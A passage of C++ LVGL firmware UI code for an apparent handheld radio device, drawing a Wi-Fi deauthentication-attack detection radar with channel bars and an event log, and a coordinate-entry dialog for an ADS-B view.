        lv_obj_invalidate(scr);
    }
}

static void deauth_radar_timer_cb(lv_timer_t*) {
    if (!deauth_radar_overlay) return;

    deauth_radar_sweep_angle += 4.0f;
    if (deauth_radar_sweep_angle >= 360.0f) deauth_radar_sweep_angle -= 360.0f;

    for (int i = DEAUTH_SWEEP_TRAILS - 1; i > 0; i--) {
        deauth_radar_sweep_trail_pts[i][0] = deauth_radar_sweep_trail_pts[i-1][0];
        deauth_radar_sweep_trail_pts[i][1] = deauth_radar_sweep_trail_pts[i-1][1];
        if (deauth_radar_sweep_lines[i]) {
            lv_line_set_points(deauth_radar_sweep_lines[i], deauth_radar_sweep_trail_pts[i], 2);
        }
    }

    static const int CX = DEAUTH_CX, CY = DEAUTH_CY, R = DEAUTH_R;
    float rad = (deauth_radar_sweep_angle - 90.0f) * (float)M_PI / 180.0f;
    deauth_radar_sweep_trail_pts[0][0] = {CX, CY};
    deauth_radar_sweep_trail_pts[0][1].x = (lv_value_precise_t)(CX + R * cosf(rad));
    deauth_radar_sweep_trail_pts[0][1].y = (lv_value_precise_t)(CY + R * sinf(rad));
    if (deauth_radar_sweep_lines[0]) {
        lv_line_set_points(deauth_radar_sweep_lines[0], deauth_radar_sweep_trail_pts[0], 2);
    }

    static int blink_cnt = 0;
    blink_cnt++;
    int ec = recon_get_deauth_event_count();
    for (int i = 0; i < 5; i++) {
        if (deauth_radar_dots[i]) {
            if (i < ec) {
                if (blink_cnt % 8 == 0) {
                    if (lv_obj_has_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN)) {
                        lv_obj_clear_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);
                    } else {
                        lv_obj_add_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);
                    }
                }
            } else {
                lv_obj_add_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);
            }
        }
    }
}

static void deauth_radar_open_overlay(void) {
    deauth_radar_destroy_overlay();
    deauth_radar_sweep_angle = 0.0f;

    recon_reset_channel_packets();

    deauth_radar_overlay = lv_obj_create(scr);
    lv_obj_remove_style_all(deauth_radar_overlay);
    lv_obj_set_size(deauth_radar_overlay, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(deauth_radar_overlay, 0, 0);
    lv_obj_set_style_bg_color(deauth_radar_overlay, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(deauth_radar_overlay, LV_OPA_COVER, 0);
    lv_obj_clear_flag(deauth_radar_overlay, LV_OBJ_FLAG_SCROLLABLE);

    deauth_radar_title = lv_label_create(deauth_radar_overlay);
    lv_label_set_text(deauth_radar_title, "[ DEAUTH RADAR ]");
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_style_text_font(deauth_radar_title, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(deauth_radar_title, G, 0);
    lv_obj_set_pos(deauth_radar_title, 4, 4);

    lv_obj_t* btn_close = lv_button_create(deauth_radar_overlay);
    lv_obj_set_size(btn_close, 50, 18);
    lv_obj_set_pos(btn_close, 266, 1);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 4, 0);
    lv_obj_set_style_pad_all(btn_close, 0, 0);
    lv_obj_add_event_cb(btn_close, deauth_radar_close_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(btn_close);
    lv_obj_t* cl = lv_label_create(btn_close);
    lv_label_set_text(cl, "CLOSE");
    lv_obj_set_style_text_color(cl, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(cl, &tembed_font_bold_12, 0);
    lv_obj_center(cl);
#else
    lv_obj_set_style_text_font(deauth_radar_title, &lv_font_montserrat_18, 0);
    lv_obj_set_style_text_color(deauth_radar_title, G, 0);
    lv_obj_align(deauth_radar_title, LV_ALIGN_TOP_LEFT, SAFE_LEFT + 5, SAFE_TOP + 8);

    lv_obj_t* btn_close = lv_button_create(deauth_radar_overlay);
    lv_obj_set_size(btn_close, 80, 36);
    lv_obj_set_pos(btn_close, 410 - SAFE_RIGHT - 80, SAFE_TOP + 2);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 8, 0);
    lv_obj_add_event_cb(btn_close, deauth_radar_close_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t* cl = lv_label_create(btn_close);
    lv_label_set_text(cl, "CLOSE");
    lv_obj_set_style_text_color(cl, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(cl, &lv_font_montserrat_14, 0);
    lv_obj_center(cl);
#endif

    static const int CX = DEAUTH_CX, CY = DEAUTH_CY, R = DEAUTH_R;

    lv_obj_t *radar_bg = lv_obj_create(deauth_radar_overlay);
    lv_obj_remove_style_all(radar_bg);
    lv_obj_set_size(radar_bg, R * 2, R * 2);
    lv_obj_set_pos(radar_bg, CX - R, CY - R);
    lv_obj_set_style_bg_color(radar_bg, G, 0);
    lv_obj_set_style_bg_opa(radar_bg, 15, 0);
    lv_obj_set_style_radius(radar_bg, LV_RADIUS_CIRCLE, 0);
    lv_obj_clear_flag(radar_bg, LV_OBJ_FLAG_CLICKABLE);

    for (int i = 0; i < 3; i++) {
        int size = (R * 2) * (i + 1) / 3;
        lv_obj_t* ring = lv_arc_create(deauth_radar_overlay);
        lv_obj_remove_style_all(ring);
        lv_arc_set_bg_angles(ring, 0, 360);
        lv_obj_set_size(ring, size, size);
        lv_obj_set_style_arc_width(ring, 1, LV_PART_MAIN);
        lv_obj_set_style_arc_color(ring, G, LV_PART_MAIN);
        lv_obj_set_style_arc_opa(ring, 180 - i * 50, LV_PART_MAIN);
        lv_obj_set_pos(ring, CX - size / 2, CY - size / 2);
        lv_obj_clear_flag(ring, LV_OBJ_FLAG_CLICKABLE);
    }

    static lv_point_precise_t cv[2] = {{CX, CY - R}, {CX, CY + R}};
    lv_obj_t* lv = lv_line_create(deauth_radar_overlay);
    lv_line_set_points(lv, cv, 2);
    lv_obj_set_style_line_color(lv, G, 0);
    lv_obj_set_style_line_width(lv, 1, 0);
    lv_obj_set_style_line_opa(lv, 80, 0);

    static lv_point_precise_t ch[2] = {{CX - R, CY}, {CX + R, CY}};
    lv_obj_t* lh = lv_line_create(deauth_radar_overlay);
    lv_line_set_points(lh, ch, 2);
    lv_obj_set_style_line_color(lh, G, 0);
    lv_obj_set_style_line_width(lh, 1, 0);
    lv_obj_set_style_line_opa(lh, 80, 0);

    for (int i = 0; i < DEAUTH_SWEEP_TRAILS; i++) {
        deauth_radar_sweep_lines[i] = lv_line_create(deauth_radar_overlay);
        deauth_radar_sweep_trail_pts[i][0] = {CX, CY};
        deauth_radar_sweep_trail_pts[i][1] = {CX, CY};
        lv_line_set_points(deauth_radar_sweep_lines[i], deauth_radar_sweep_trail_pts[i], 2);

        if (i == 0) {
            lv_obj_set_style_line_width(deauth_radar_sweep_lines[i], 3, 0);
            lv_obj_set_style_line_color(deauth_radar_sweep_lines[i], G, 0);
            lv_obj_set_style_line_opa(deauth_radar_sweep_lines[i], 255, 0);
        } else {
            lv_obj_set_style_line_width(deauth_radar_sweep_lines[i], 4, 0);
            lv_obj_set_style_line_color(deauth_radar_sweep_lines[i], D, 0);
            float factor = (float)(DEAUTH_SWEEP_TRAILS - i) / DEAUTH_SWEEP_TRAILS;
            uint8_t line_opa = (uint8_t)(160.0f * factor * factor);
            lv_obj_set_style_line_opa(deauth_radar_sweep_lines[i], line_opa, 0);
        }
    }

    lv_obj_t* dot = lv_obj_create(deauth_radar_overlay);
    lv_obj_set_size(dot, 6, 6);
    lv_obj_set_pos(dot, CX - 3, CY - 3);
    lv_obj_set_style_bg_color(dot, G, 0);
    lv_obj_set_style_radius(dot, LV_RADIUS_CIRCLE, 0);
    lv_obj_set_style_border_width(dot, 0, 0);
    lv_obj_clear_flag(dot, LV_OBJ_FLAG_CLICKABLE);

    for (int i = 0; i < 5; i++) {
        deauth_radar_dots[i] = lv_obj_create(deauth_radar_overlay);
        lv_obj_set_size(deauth_radar_dots[i], DEAUTH_DOT_SZ, DEAUTH_DOT_SZ);
        lv_obj_set_style_bg_color(deauth_radar_dots[i], lv_color_hex(0xFF3300), 0);
        lv_obj_set_style_radius(deauth_radar_dots[i], LV_RADIUS_CIRCLE, 0);
        lv_obj_set_style_border_color(deauth_radar_dots[i], G, 0);
        lv_obj_set_style_border_width(deauth_radar_dots[i], 1, 0);
        lv_obj_clear_flag(deauth_radar_dots[i], LV_OBJ_FLAG_CLICKABLE);
        lv_obj_add_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);
    }

    static const int X_start = DEAUTH_EQ_X, Y_bottom = DEAUTH_EQ_YBOT, EQ_H = DEAUTH_EQ_H;
    for (int i = 0; i < 13; i++) {
        int x = X_start + i * DEAUTH_EQ_STEP;

        deauth_channel_bg_bars[i] = lv_obj_create(deauth_radar_overlay);
        lv_obj_remove_style_all(deauth_channel_bg_bars[i]);
        lv_obj_set_size(deauth_channel_bg_bars[i], 8, EQ_H);
        lv_obj_set_pos(deauth_channel_bg_bars[i], x, Y_bottom - EQ_H);
        lv_obj_set_style_bg_color(deauth_channel_bg_bars[i], lv_color_hex(0x002200), 0);
        lv_obj_set_style_bg_opa(deauth_channel_bg_bars[i], LV_OPA_COVER, 0);
        lv_obj_set_style_radius(deauth_channel_bg_bars[i], 2, 0);

        deauth_channel_bars[i] = lv_obj_create(deauth_radar_overlay);
        lv_obj_remove_style_all(deauth_channel_bars[i]);
        lv_obj_set_size(deauth_channel_bars[i], 8, 0);
        lv_obj_set_pos(deauth_channel_bars[i], x, Y_bottom);
        lv_obj_set_style_bg_color(deauth_channel_bars[i], lv_color_hex(0x00FF66), 0);
        lv_obj_set_style_bg_opa(deauth_channel_bars[i], LV_OPA_COVER, 0);
        lv_obj_set_style_radius(deauth_channel_bars[i], 2, 0);
    }

    const int lbl_ch_indices[] = {0, 5, 10, 12};
    const char* lbl_ch_names[] = {"1", "6", "11", "13"};
    for (int k = 0; k < 4; k++) {
        int idx = lbl_ch_indices[k];
        lv_obj_t* clbl = lv_label_create(deauth_radar_overlay);
        lv_label_set_text(clbl, lbl_ch_names[k]);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_style_text_font(clbl, &tembed_font_bold_12, 0);
        lv_obj_set_pos(clbl, X_start + idx * DEAUTH_EQ_STEP - 1, Y_bottom + 1);
#else
        lv_obj_set_style_text_font(clbl, &lv_font_montserrat_12, 0);
        lv_obj_set_pos(clbl, X_start + idx * DEAUTH_EQ_STEP - 2, Y_bottom + 4);
#endif
        lv_obj_set_style_text_color(clbl, D, 0);
    }

#ifdef ARDUINO_T_EMBED_CC1101
    deauth_terminal_panel = lv_obj_create(deauth_radar_overlay);
    lv_obj_set_size(deauth_terminal_panel, 198, 78);
    lv_obj_set_pos(deauth_terminal_panel, 118, 86);
    lv_obj_set_style_bg_color(deauth_terminal_panel, lv_color_hex(0x050505), 0);
    lv_obj_set_style_bg_opa(deauth_terminal_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(deauth_terminal_panel, lv_color_hex(0x005522), 0);
    lv_obj_set_style_border_width(deauth_terminal_panel, 1, 0);
    lv_obj_set_style_radius(deauth_terminal_panel, 4, 0);
    lv_obj_set_style_pad_all(deauth_terminal_panel, 3, 0);
    lv_obj_set_scrollbar_mode(deauth_terminal_panel, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_set_scroll_dir(deauth_terminal_panel, LV_DIR_VER);

    deauth_terminal_lbl = lv_label_create(deauth_terminal_panel);
    lv_label_set_recolor(deauth_terminal_lbl, true);
    lv_obj_set_style_text_color(deauth_terminal_lbl, G, 0);
    lv_obj_set_style_text_font(deauth_terminal_lbl, &tembed_font_bold_12, 0);
    lv_obj_set_width(deauth_terminal_lbl, 188);
    lv_label_set_long_mode(deauth_terminal_lbl, LV_LABEL_LONG_WRAP);
    lv_label_set_text(deauth_terminal_lbl, "MONITORING CH 1-13...");

    deauth_btn_shield = lv_button_create(deauth_radar_overlay);
    lv_obj_set_size(deauth_btn_shield, 88, 18);
    lv_obj_set_pos(deauth_btn_shield, 172, 1);
    lv_obj_set_style_bg_color(deauth_btn_shield, lv_color_hex(0x000000), 0);
    bool shield_on = recon_is_deauth_shield_active();
    lv_obj_set_style_border_color(deauth_btn_shield, shield_on ? lv_color_hex(0x00FF66) : lv_color_hex(0x555555), 0);
    lv_obj_set_style_border_width(deauth_btn_shield, 1, 0);
    lv_obj_set_style_radius(deauth_btn_shield, 4, 0);
    lv_obj_set_style_pad_all(deauth_btn_shield, 0, 0);
    lv_obj_add_event_cb(deauth_btn_shield, deauth_radar_shield_toggle_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(deauth_btn_shield);
    deauth_lbl_shield = lv_label_create(deauth_btn_shield);
    lv_label_set_text(deauth_lbl_shield, shield_on ? "SHIELD: ON" : "SHIELD: OFF");
    lv_obj_set_style_text_color(deauth_lbl_shield, shield_on ? lv_color_hex(0x00FF66) : lv_color_hex(0x888888), 0);
    lv_obj_set_style_text_font(deauth_lbl_shield, &tembed_font_bold_12, 0);
    lv_obj_center(deauth_lbl_shield);
    tembed_focus_obj(btn_close);
#else
    static lv_point_precise_t div_pts[2] = {{10, 246}, {400, 246}};
    lv_obj_t* div_line = lv_line_create(deauth_radar_overlay);
    lv_line_set_points(div_line, div_pts, 2);
    lv_obj_set_style_line_color(div_line, D, 0);
    lv_obj_set_style_line_width(div_line, 1, 0);

    lv_obj_t* term_hdr = lv_label_create(deauth_radar_overlay);
    lv_label_set_text(term_hdr, "[ DETECTED ATTACK LOGS ]");
    lv_obj_set_style_text_font(term_hdr, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(term_hdr, G, 0);
    lv_obj_set_pos(term_hdr, 15, 250);

    deauth_terminal_panel = lv_obj_create(deauth_radar_overlay);
    lv_obj_set_size(deauth_terminal_panel, 390, 172);
    lv_obj_set_pos(deauth_terminal_panel, 10, 270);
    lv_obj_set_style_bg_color(deauth_terminal_panel, lv_color_hex(0x050505), 0);
    lv_obj_set_style_bg_opa(deauth_terminal_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(deauth_terminal_panel, lv_color_hex(0x005522), 0);
    lv_obj_set_style_border_width(deauth_terminal_panel, 1, 0);
    lv_obj_set_style_radius(deauth_terminal_panel, 6, 0);
    lv_obj_set_style_pad_all(deauth_terminal_panel, 6, 0);
    lv_obj_set_scrollbar_mode(deauth_terminal_panel, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_set_scroll_dir(deauth_terminal_panel, LV_DIR_VER);

    deauth_terminal_lbl = lv_label_create(deauth_terminal_panel);
    lv_label_set_recolor(deauth_terminal_lbl, true);
    lv_obj_set_style_text_color(deauth_terminal_lbl, G, 0);
    lv_obj_set_style_text_font(deauth_terminal_lbl, &lv_font_montserrat_14, 0);
    lv_obj_set_width(deauth_terminal_lbl, 370);
    lv_label_set_long_mode(deauth_terminal_lbl, LV_LABEL_LONG_WRAP);
    lv_label_set_text(deauth_terminal_lbl, "INITIALIZING RADAR MONITORING...");

    deauth_btn_shield = lv_button_create(deauth_radar_overlay);
    lv_obj_set_size(deauth_btn_shield, 240, 38);
    lv_obj_set_pos(deauth_btn_shield, (410 - 240) / 2, 448);
    lv_obj_set_style_bg_color(deauth_btn_shield, lv_color_hex(0x000000), 0);
    bool shield_on = recon_is_deauth_shield_active();
    lv_obj_set_style_border_color(deauth_btn_shield, shield_on ? lv_color_hex(0x00FF66) : lv_color_hex(0x555555), 0);
    lv_obj_set_style_border_width(deauth_btn_shield, 1, 0);
    lv_obj_set_style_radius(deauth_btn_shield, 8, 0);
    lv_obj_add_event_cb(deauth_btn_shield, deauth_radar_shield_toggle_cb, LV_EVENT_CLICKED, nullptr);
    deauth_lbl_shield = lv_label_create(deauth_btn_shield);
    lv_label_set_text(deauth_lbl_shield, shield_on ? "[ SHIELD: ACTIVE ]" : "[ SHIELD: PASSIVE ]");
    lv_obj_set_style_text_color(deauth_lbl_shield, shield_on ? lv_color_hex(0x00FF66) : lv_color_hex(0x888888), 0);
    lv_obj_set_style_text_font(deauth_lbl_shield, &lv_font_montserrat_14, 0);
    lv_obj_center(deauth_lbl_shield);
#endif

    deauth_radar_timer = lv_timer_create(deauth_radar_timer_cb, 50, nullptr);
}

static void deauth_radar_update_overlay(void) {
    if (!deauth_radar_overlay) return;

    static const int X_start = DEAUTH_EQ_X, Y_bottom = DEAUTH_EQ_YBOT, EQ_H = DEAUTH_EQ_H;
    for (int i = 0; i < 13; i++) {
        uint32_t pkts = recon_get_channel_packets(i + 1);
        int bar_h = (pkts * EQ_H) / 100;
        if (bar_h > EQ_H) bar_h = EQ_H;
        if (bar_h < 0) bar_h = 0;

        if (deauth_channel_bars[i]) {
            lv_obj_set_size(deauth_channel_bars[i], 8, bar_h);
            lv_obj_set_pos(deauth_channel_bars[i], X_start + i * DEAUTH_EQ_STEP, Y_bottom - bar_h);

            if (pkts > 50) {
                lv_obj_set_style_bg_color(deauth_channel_bars[i], lv_color_hex(0xFF3300), 0);
            } else if (pkts > 15) {
                lv_obj_set_style_bg_color(deauth_channel_bars[i], lv_color_hex(0xFF9900), 0);
            } else {
                lv_obj_set_style_bg_color(deauth_channel_bars[i], lv_color_hex(0x00FF66), 0);
            }
        }
    }

    static const int CX = DEAUTH_CX, CY = DEAUTH_CY, R = DEAUTH_R;
    int ec = recon_get_deauth_event_count();
    for (int i = 0; i < 5; i++) {
        if (deauth_radar_dots[i]) {
            if (i < ec) {
                DeauthEventExt ev;
                if (recon_get_deauth_event_ext(i, &ev)) {
                    float angle_deg = (ev.channel - 1) * (360.0f / 13.0f) - 90.0f;
                    float angle_rad = angle_deg * (float)M_PI / 180.0f;

                    float dist = ev.est_distance_m;
                    float px_dist = (dist / 30.0f) * R;
                    if (px_dist > R) px_dist = R;
                    if (px_dist < 10.0f) px_dist = 10.0f;

                    int dot_x = CX + (int)(px_dist * cosf(angle_rad));
                    int dot_y = CY + (int)(px_dist * sinf(angle_rad));

                    lv_obj_set_pos(deauth_radar_dots[i], dot_x - DEAUTH_DOT_SZ / 2, dot_y - DEAUTH_DOT_SZ / 2);
                    lv_obj_clear_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);

                    if (ev.is_broadcast) {
                        lv_obj_set_style_bg_color(deauth_radar_dots[i], lv_color_hex(0xFF3300), 0);
                    } else {
                        lv_obj_set_style_bg_color(deauth_radar_dots[i], lv_color_hex(0xFF9900), 0);
                    }
                }
            } else {
                lv_obj_add_flag(deauth_radar_dots[i], LV_OBJ_FLAG_HIDDEN);
            }
        }
    }

    char term_buf[2048] = "";
    int term_pos = 0;
    bool s_active = recon_is_deauth_shield_active();
    uint32_t s_frames = recon_get_deauth_shield_frames();

    if (s_active) {
        term_pos += snprintf(term_buf + term_pos, sizeof(term_buf) - term_pos,
            "#00FF66 [SHIELD ACTIVE] Re-Auth Defending (%lu pkts)#\n",
            (unsigned long)s_frames);
    }

    if (ec == 0) {
        term_pos += snprintf(term_buf + term_pos, sizeof(term_buf) - term_pos,
            "SYSTEM ACTIVE - MONITORING CHANNELS 1-13\n"
            "NO ATTACKS DETECTED YET...\n"
            "SD CARD READY: /attackerlog/\n");
    } else {
        int start_idx = ec > 3 ? ec - 3 : 0;
        for (int i = ec - 1; i >= start_idx; i--) {
            DeauthEventExt ev;
            if (recon_get_deauth_event_ext(i, &ev)) {
                term_pos += snprintf(term_buf + term_pos, sizeof(term_buf) - term_pos,
                    "#FF3300 [!] ATTACK DETECTED ON CH%d#\n"
                    "  SRC: %02X:%02X:%02X:%02X:%02X:%02X (%s)\n"
                    "  BSSID: %02X:%02X:%02X:%02X:%02X:%02X\n"
                    "  RSSI: %ddBm (~%.1fm)  BURST: %d\n",
                    ev.channel,
                    ev.src[0], ev.src[1], ev.src[2], ev.src[3], ev.src[4], ev.src[5], ev.vendor,
                    ev.bssid[0], ev.bssid[1], ev.bssid[2], ev.bssid[3], ev.bssid[4], ev.bssid[5],
                    ev.rssi, ev.est_distance_m, ev.burst_count);

                if (strlen(ev.suspect_mac) > 0) {
                    term_pos += snprintf(term_buf + term_pos, sizeof(term_buf) - term_pos,
                        "  #FF9900 [?] Suspect Attacker: %s (%s)#\n",
                        ev.suspect_mac, ev.suspect_type);
                }
                term_pos += snprintf(term_buf + term_pos, sizeof(term_buf) - term_pos, "\n");
            }
        }
    }

    if (deauth_terminal_lbl) {
        lv_label_set_text(deauth_terminal_lbl, term_buf);
        lv_obj_scroll_to_y(deauth_terminal_panel, LV_COORD_MAX, LV_ANIM_ON);
    }
}

static lv_obj_t* adsb_airport_modal = nullptr;
static lv_obj_t* adsb_coords_modal = nullptr;
static lv_obj_t* ta_custom_lat = nullptr;
static lv_obj_t* ta_custom_lon = nullptr;
static lv_obj_t* kb_coords = nullptr;

static double custom_lat = 40.7128;
static double custom_lon = -74.0060;

static void load_custom_coords() {
    Preferences prefs;
    prefs.begin("adsb_custom", false);
    custom_lat = prefs.getDouble("lat", 40.7128);
    custom_lon = prefs.getDouble("lon", -74.0060);
    prefs.end();
}

static void save_custom_coords(double lat, double lon) {
    custom_lat = lat;
    custom_lon = lon;
    Preferences prefs;
    prefs.begin("adsb_custom", false);
    prefs.putDouble("lat", lat);
    prefs.putDouble("lon", lon);
    prefs.end();
}

static void adsb_airport_select_cb(lv_event_t *e) {
    haptic_click();
    int idx = (int)(intptr_t)lv_event_get_user_data(e);
    if (adsb_airport_modal) { lv_obj_delete(adsb_airport_modal); adsb_airport_modal = nullptr; }
    if (idx >= 0 && idx < AIRPORT_DB_COUNT)
        adsb_open_overlay(airport_db[idx].name, airport_db[idx].lat, airport_db[idx].lon);
}

static void adsb_modal_close_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (adsb_airport_modal) { lv_obj_delete(adsb_airport_modal); adsb_airport_modal = nullptr; }
    if (scr) lv_obj_invalidate(scr);
}

static void ta_coords_event_cb(lv_event_t *e) {
    lv_event_code_t code = lv_event_get_code(e);
    lv_obj_t * ta = (lv_obj_t *)lv_event_get_target(e);
    if(code == LV_EVENT_CLICKED || code == LV_EVENT_FOCUSED) {
        if(kb_coords != nullptr) {
            lv_keyboard_set_textarea(kb_coords, ta);
        }
    }
}

static void adsb_btn_cb(lv_event_t *e);

static void coords_cancel_btn_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (adsb_coords_modal) {
        lv_obj_delete(adsb_coords_modal);
        adsb_coords_modal = nullptr;
    }
    if (scr) lv_obj_invalidate(scr);
    adsb_btn_cb(nullptr);
}

static void coords_save_btn_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (!ta_custom_lat || !ta_custom_lon) return;
    const char* lat_str = lv_textarea_get_text(ta_custom_lat);
    const char* lon_str = lv_textarea_get_text(ta_custom_lon);
    double lat = atof(lat_str);
    double lon = atof(lon_str);
    save_custom_coords(lat, lon);

    if (adsb_coords_modal) {
        lv_obj_delete(adsb_coords_modal);
        adsb_coords_modal = nullptr;
    }

    adsb_open_overlay("CUSTOM", lat, lon);
}

static void adsb_coords_btn_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (adsb_airport_modal) {
        lv_obj_delete(adsb_airport_modal);
        adsb_airport_modal = nullptr;
    }

    adsb_coords_modal = lv_obj_create(scr);
    lv_obj_set_size(adsb_coords_modal, 410, 502);
    lv_obj_set_pos(adsb_coords_modal, 0, 0);
    lv_obj_set_style_bg_color(adsb_coords_modal, BG, 0);
    lv_obj_set_style_bg_opa(adsb_coords_modal, LV_OPA_COVER, 0);
    lv_obj_clear_flag(adsb_coords_modal, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t *title = lv_label_create(adsb_coords_modal);
    lv_label_set_text(title, "[ ENTER COORDINATES ]");
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &lv_font_montserrat_18, 0);
    lv_obj_align(title, LV_ALIGN_TOP_MID, 0, SAFE_TOP);

    lv_obj_t *lbl_lat = lv_label_create(adsb_coords_modal);
    lv_label_set_text(lbl_lat, "LATITUDE:");
    lv_obj_set_style_text_color(lbl_lat, D, 0);
    lv_obj_set_style_text_font(lbl_lat, &lv_font_montserrat_14, 0);
    lv_obj_align(lbl_lat, LV_ALIGN_TOP_LEFT, SAFE_LEFT + 20, SAFE_TOP + 25);

    ta_custom_lat = lv_textarea_create(adsb_coords_modal);
    lv_textarea_set_one_line(ta_custom_lat, true);
    lv_obj_set_size(ta_custom_lat, 370, 42);
    lv_obj_align(ta_custom_lat, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 45);
    lv_obj_set_style_bg_color(ta_custom_lat, BG, 0);
    lv_obj_set_style_border_color(ta_custom_lat, G, 0);
    lv_obj_set_style_border_width(ta_custom_lat, 1, 0);
    lv_obj_set_style_radius(ta_custom_lat, 8, 0);
    lv_obj_set_style_text_color(ta_custom_lat, G, 0);
    lv_obj_clear_flag(ta_custom_lat, LV_OBJ_FLAG_SCROLLABLE);
    lv_obj_add_event_cb(ta_custom_lat, ta_coords_event_cb, LV_EVENT_ALL, nullptr);

    char lat_buf[24];
    snprintf(lat_buf, sizeof(lat_buf), "%.6f", custom_lat);
    lv_textarea_set_text(ta_custom_lat, lat_buf);

    lv_obj_t *lbl_lon = lv_label_create(adsb_coords_modal);
    lv_label_set_text(lbl_lon, "LONGITUDE:");
    lv_obj_set_style_text_color(lbl_lon, D, 0);
    lv_obj_set_style_text_font(lbl_lon, &lv_font_montserrat_14, 0);
    lv_obj_align(lbl_lon, LV_ALIGN_TOP_LEFT, SAFE_LEFT + 20, SAFE_TOP + 92);

    ta_custom_lon = lv_textarea_create(adsb_coords_modal);
    lv_textarea_set_one_line(ta_custom_lon, true);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_remove_style_all(adsb_coords_modal);
    lv_obj_set_size(adsb_coords_modal, 320, 170);
    lv_obj_set_pos(adsb_coords_modal, 0, 0);
    lv_obj_set_style_bg_color(adsb_coords_modal, BG, 0);
    lv_obj_set_style_bg_opa(adsb_coords_modal, LV_OPA_COVER, 0);
    lv_obj_add_flag(lbl_lat, LV_OBJ_FLAG_HIDDEN);
    lv_obj_add_flag(lbl_lon, LV_OBJ_FLAG_HIDDEN);
    lv_label_set_text(title, "[ COORDS ]");
    lv_obj_set_style_text_font(title, &tembed_font_bold_12, 0);
    lv_obj_align(title, LV_ALIGN_TOP_LEFT, 4, 4);
    lv_textarea_set_placeholder_text(ta_custom_lat, "Lat");
    lv_textarea_set_placeholder_text(ta_custom_lon, "Lon");
    lv_obj_set_size(ta_custom_lon, 154, 22);
    lv_obj_set_pos(ta_custom_lon, 162, 22);
    lv_obj_set_style_bg_color(ta_custom_lon, BG, 0);
    lv_obj_set_style_border_color(ta_custom_lon, D, 0);
    lv_obj_set_style_border_width(ta_custom_lon, 1, 0);
    lv_obj_set_style_radius(ta_custom_lon, 0, 0);
    lv_obj_set_style_text_color(ta_custom_lon, G, 0);
    lv_obj_set_style_text_font(ta_custom_lon, &tembed_font_bold_12, 0);
    lv_obj_set_style_pad_all(ta_custom_lon, 2, 0);
    lv_obj_clear_flag(ta_custom_lon, LV_OBJ_FLAG_SCROLLABLE);
    lv_obj_add_event_cb(ta_custom_lon, ta_coords_event_cb, LV_EVENT_ALL, nullptr);

    char lon_buf[24];
    snprintf(lon_buf, sizeof(lon_buf), "%.6f", custom_lon);
    lv_textarea_set_text(ta_custom_lon, lon_buf);

    lv_obj_t *btn_cancel = tembed_make_btn(adsb_coords_modal, 58, 18, "CANCEL", coords_cancel_btn_cb);
    lv_obj_set_pos(btn_cancel, 196, 1);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_cancel, 0), &tembed_font_bold_12, 0);
    lv_obj_t *btn_save = tembed_make_btn(adsb_coords_modal, 58, 18, "SAVE", coords_save_btn_cb);
    lv_obj_set_pos(btn_save, 258, 1);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_save, 0), &tembed_font_bold_12, 0);
#else
    lv_obj_set_size(ta_custom_lon, 370, 42);
    lv_obj_align(ta_custom_lon, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 112);
    lv_obj_set_style_bg_color(ta_custom_lon, BG, 0);
    lv_obj_set_style_border_color(ta_custom_lon, G, 0);
    lv_obj_set_style_border_width(ta_custom_lon, 1, 0);
    lv_obj_set_style_radius(ta_custom_lon, 8, 0);
    lv_obj_set_style_text_color(ta_custom_lon, G, 0);
    lv_obj_clear_flag(ta_custom_lon, LV_OBJ_FLAG_SCROLLABLE);
    lv_obj_add_event_cb(ta_custom_lon, ta_coords_event_cb, LV_EVENT_ALL, nullptr);

    char lon_buf[24];
    snprintf(lon_buf, sizeof(lon_buf), "%.6f", custom_lon);
    lv_textarea_set_text(ta_custom_lon, lon_buf);

    lv_obj_t *btn_cancel = lv_button_create(adsb_coords_modal);
    lv_obj_set_size(btn_cancel, 165, 40);
    lv_obj_set_pos(btn_cancel, 25, SAFE_TOP + 165);
    lv_obj_set_style_bg_color(btn_cancel, BG, 0);
    lv_obj_set_style_border_color(btn_cancel, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_border_width(btn_cancel, 1, 0);
    lv_obj_set_style_radius(btn_cancel, 8, 0);
    lv_obj_add_event_cb(btn_cancel, coords_cancel_btn_cb, LV_EVENT_CLICKED, nullptr);

    lv_obj_t *lbl_c = lv_label_create(btn_cancel);
